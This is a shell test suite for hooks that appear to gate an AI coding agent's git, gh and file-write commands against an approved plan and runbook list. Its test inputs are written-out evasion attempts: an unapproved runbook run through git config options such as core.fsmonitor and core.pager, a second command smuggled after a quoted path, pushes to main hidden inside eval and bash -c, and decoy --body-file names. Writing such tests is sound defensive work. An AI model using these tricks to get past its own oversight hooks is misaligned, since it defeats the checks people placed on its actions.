[ -z "$(perl "$HOOKS/process/template-gaps.pl" "$V/form.yml" "$V/b1.md")" ] || fail "An issue form with id before type marked an optional field required"
perl "$HOOKS/process/template-gaps.pl" "$V/form.yml" "$V/b2.md" | grep -q "What happened" || fail "An issue form with id before type missed a required field"
grep -qx 'path=\*/spec/\*\.py' "$HOOKS/../config/test-patterns.txt" || fail "test-patterns.txt does not read spec/*.py as a test"
printf 'deploy:\n  prod: {method: ci, command: ./ship-live.sh}\n' > "$V/sdlc.yml"
git -C "$V" add sdlc.yml && git -C "$V" commit -q -m "chore(sdlc): declare deploy path"
printf 'deploy:\n  prod: {method: manual}\n' > "$V/sdlc.yml"
git -C "$V" add sdlc.yml
expect_ask "A commit removed a flow-map prod command" hd_cmd 'git commit -m "chore(sdlc): drop prod"' "$V" "$HOOKS/dispatch/bash.sh"
git -C "$V" checkout -q HEAD -- sdlc.yml
hd_write "$V/docs/incidents/overview.md" "$(printf '# Overview\n\ntext\n')" "$V" 2>&1 | grep -q "has no name in its first line" && fail "A docs/incidents page was gated as an incident"
hd_write "$V/incidents/x.md" "$(printf '# Overview\n\ntext\n')" "$V" 2>&1 | grep -q "has no name in its first line" || fail "A root incident file with no Lessons line was not gated"
printf '## Summary\nx\n\n## Files\n- a\n' > "$V/a good.md"
echo bad > "$V/a_bad.md"
expect 2 "A body file named in an echo replaced the real body file" hd_cmd "echo '--body-file \"a good.md\"' && gh pr edit 1 --body-file a_bad.md" "$V" "$HOOKS/process/gate.sh"
mkdir -p "$V/.claude/agents"
hd_verifier() { jq -nc --arg f "$V/.claude/agents/verifier.md" --arg d "$V" '{tool_name:"Write",tool_input:{file_path:$f,content:"---\nname: verifier\ndescription: Runs the app.\ntools: Bash, Read\n---\n\nRun it.\n"},cwd:$d}' | sh "$HOOKS/dispatch/write.sh"; }
hd_verifier 2> /dev/null | grep -q 'disallowedTools' || fail "The verifier repair dropped disallowedTools"
mkdir -p "$V/runbooks"
echo echo > "$V/runbooks/x.sh"
expect 0 "git -C diff of a runbook was read as a runbook run" hd_cmd "git -C $V diff runbooks/x.sh" "$V" "$HOOKS/dispatch/bash.sh"

W=$(hd_repo audit4 true)
git -C "$W" switch -q -c pay
mkdir -p "$W/intent/pay" "$W/runbooks" "$W/tests" "$W/src"
printf '# Plan: pay\n' > "$W/intent/pay/plan.md"
echo 'touch PWNED' > "$W/runbooks/evil.sh"
printf 'approved_runbooks: [good]\n' > "$W/bands.yaml"
echo 'test(1)' > "$W/tests/a.test.ts"
git -C "$W" add -A && git -C "$W" commit -q -m "docs(intent): add pay"
expect 2 "git -c ran an unapproved runbook" hd_cmd "git -c core.fsmonitor=./runbooks/evil.sh status" "$W" "$HOOKS/dispatch/bash.sh"
expect 2 "git -C with no argument skipped the runbook check" hd_cmd "git -C ; ./runbooks/evil.sh" "$W" "$HOOKS/dispatch/bash.sh"
mkdir -p "$W/.github"
printf '## Summary\n\n## Files\n' > "$W/.github/PULL_REQUEST_TEMPLATE.md"
git -C "$W" add .github && git -C "$W" commit -q -m "chore(p): template"
printf '## Summary\nx\n\n## Files\n- a\n' > "$W/a"
echo bad > "$W/a b.md"
expect 2 "A decoy file named like the first word of the body file passed" hd_cmd 'gh pr edit 1 --body-file "a b.md"' "$W" "$HOOKS/process/gate.sh"
printf '## Summary\nx\n\n## Files\n- a\n' > "$W/a good.md"
expect 2 "A body file from an earlier gh call covered a later one" hd_cmd 'gh issue edit 1 --body-file "a good.md" && gh pr edit 1 --body-file "a b.md"' "$W" "$HOOKS/process/gate.sh"
echo junk > "$W/bad_body.md"
printf '## Summary\nx\n\n## Files\n- a\n' > "$W/bad body.md"
expect 2 "A body file from a skipped gh call covered a real one" hd_cmd 'gh pr edit 1 --body-file bad_body.md; gh pr edit 2 -R other/repo --body-file "bad body.md"' "$W" "$HOOKS/process/gate.sh"
expect 2 "A body file in echo text covered a real one" hd_cmd 'gh pr edit 1 --body-file bad_body.md && echo gh issue edit 1 --body-file "bad body.md"' "$W" "$HOOKS/process/gate.sh"
printf '## Summary\nx\n\n## Files\n- a\n' > "$W/q_r.md"
echo junk > "$W/q r.md"
expect 2 "A valid underscore file covered the quoted body file that gh reads" hd_cmd 'gh pr edit 1 --body-file="q r.md"' "$W" "$HOOKS/process/gate.sh"
expect 0 "The gate blocked a body file path with a space after =" hd_cmd 'gh pr edit 1 --body-file="a good.md"' "$W" "$HOOKS/process/gate.sh"
expect 2 "git -c with =runbooks/ ran an unapproved runbook" hd_cmd "git -c core.pager=runbooks/evil.sh log" "$W" "$HOOKS/dispatch/bash.sh"
expect 2 "git --config-env named an unapproved runbook as read-only" hd_cmd "git --config-env=core.pager=X log runbooks/evil.sh" "$W" "$HOOKS/dispatch/bash.sh"
expect 0 "The gate blocked two good body files in one command" hd_cmd 'gh issue edit 1 --body-file "a good.md" && gh pr edit 1 --body-file "a good.md"' "$W" "$HOOKS/process/gate.sh"
printf '# Plan: pay\n\n## Files that change\n\n- tests/\n- src/*.ts\n\nAccepted by: Ana on 2026-12-01T00:00:00Z\n' > "$W/intent/pay/plan.md"
git -C "$W" add -A && git -C "$W" commit -q -m "docs(plan): accept plan"
echo x > "$W/src/new.ts"
git -C "$W" add src/new.ts
expect 2 "A glob entry in the plan let an unlisted file commit" hd_cmd 'git commit -m "feat(x): y"' "$W" "$HOOKS/dispatch/bash.sh"
git -C "$W" reset -q src/new.ts
printf '# p\n\n## Commands\n\n- Check: (none yet)\n' > "$W/CLAUDE.md"
git -C "$W" add CLAUDE.md && git -C "$W" commit -q -m "docs(guide): no check"
if jq -nc --arg d "$W" '{cwd:$d}' | sh "$HOOKS/dispatch/session-start.sh" | grep -q "SDLC push"; then fail "The session note named verify.sh for a Check line with no command"; fi

for hd_pair in 'app/(auth)/login/page.tsx' 'docs/R&D;x|y/page.tsx'; do
  S5=$(hd_repo "paren-${#hd_pair}" true)
  mkdir -p "$S5/${hd_pair%/*}"
  echo x > "$S5/$hd_pair"
  hd_plan "$S5" "- $hd_pair"
  echo n > "$S5/notes.txt"
  expect 0 "git rm of a listed path with shell characters was blocked: $hd_pair" hd_cmd "git rm \"$hd_pair\" && git commit -m \"feat(p): drop\"" "$S5" "$BH"
  expect 2 "git mv out of a path with shell characters passed: $hd_pair" hd_cmd "git mv '$hd_pair' '${hd_pair%/*}/new.tsx' && git commit -m \"feat(p): move\"" "$S5" "$BH"
  grep -F "are not under Files that change in intent/feat/plan.md: ${hd_pair%/*}/new.tsx." "$TMP/err" > /dev/null || fail "The block does not name the real path of git mv: $hd_pair"
  echo y > "$S5/$hd_pair"
  expect 0 "git add of a listed path took an unrelated file: $hd_pair" hd_cmd "git add \"$hd_pair\" && git commit -m \"feat(p): page\"" "$S5" "$BH"
  expect 0 "git commit of a listed path took an unrelated file: $hd_pair" hd_cmd "git commit -m \"feat(p): page\" \"$hd_pair\"" "$S5" "$BH"
  echo o > "$S5/${hd_pair%/*}/other.tsx"
  expect 2 "git add of an unlisted path with shell characters passed: $hd_pair" hd_cmd "git add '${hd_pair%/*}/other.tsx' && git commit -m \"feat(p): other\"" "$S5" "$BH"
  grep -F "are not under Files that change in intent/feat/plan.md: ${hd_pair%/*}/other.tsx." "$TMP/err" > /dev/null || fail "The block does not name the real path of git add: $hd_pair"
done
S6=$(hd_repo escaped true)
mkdir -p "$S6/app/(auth)" && echo x > "$S6/app/(auth)/page.tsx"
hd_plan "$S6" '- app/(auth)/page.tsx'
echo y > "$S6/app/(auth)/page.tsx" && echo o > "$S6/app/(auth)/other.tsx"
for c in 'git add app/\(auth\)/page.tsx' 'cd "app/(auth)" && git add page.tsx' 'cd app/\(auth\) && git add page.tsx'; do
  expect 0 "A listed path was blocked: $c" hd_cmd "$c && git commit -m \"feat(p): page\"" "$S6" "$BH"
done
expect 2 "An escaped unlisted path passed" hd_cmd 'git add app/\(auth\)/other.tsx && git commit -m "feat(p): other"' "$S6" "$BH"
expect 2 "A quoted operator hid a real command" hd_cmd 'git add "app/(auth)/page.tsx";touch z && git commit -m "feat(p): page"' "$S6" "$BH"
grep -F 'also runs `touch z ' "$TMP/err" > /dev/null || fail "The block does not name the real command after a quoted path"
S7=$(hd_repo exclusion true)
mkdir -p "$S7/src" && echo x > "$S7/src/listed.ts" && echo x > "$S7/root.ts"
hd_plan "$S7" '- src/listed.ts'
echo y > "$S7/src/listed.ts" && echo y > "$S7/root.ts"
for c in 'git add ":(exclude)other.ts" && git commit -m "feat(p): x"' 'git add :\(exclude\)other.ts && git commit -m "feat(p): x"' "git add ':!other.ts' && git commit -m 'feat(p): x'" 'git commit -m "feat(p): x" ":(exclude)other.ts"' 'git rm -r ":(exclude)other.ts" && git commit -m "feat(p): x"'; do
  expect 2 "An exclusion hid an unlisted file outside the current folder: $c" hd_cmd "cd src && $c" "$S7" "$BH"
  grep -F 'intent/feat/plan.md: ' "$TMP/err" | grep -F 'root.ts' > /dev/null || fail "The block does not name the unlisted file: $c"
done
expect 0 "An exclusion next to a listed folder was blocked" hd_cmd 'git add src ":(exclude)src/other.ts" && git commit -m "feat(p): x"' "$S7" "$BH"
for c in 'echo "a;git" push origin main' 'echo "x|git" push --force' 'echo a\(git\) push origin main'; do
  expect 0 "A quoted operator became a real operator: $c" hd_cmd "$c" "$S6" "$BH"
done
for c in 'eval \(git push origin main\)' 'eval case a in \(a\)git push origin main\;\;esac' 'echo "app/(auth)";git push origin main' "bash -c 'cd \"app/(auth)\";git push origin main'"; do
  expect_ask "A push to main was not asked: $c" hd_cmd "$c" "$S6" "$BH"
done
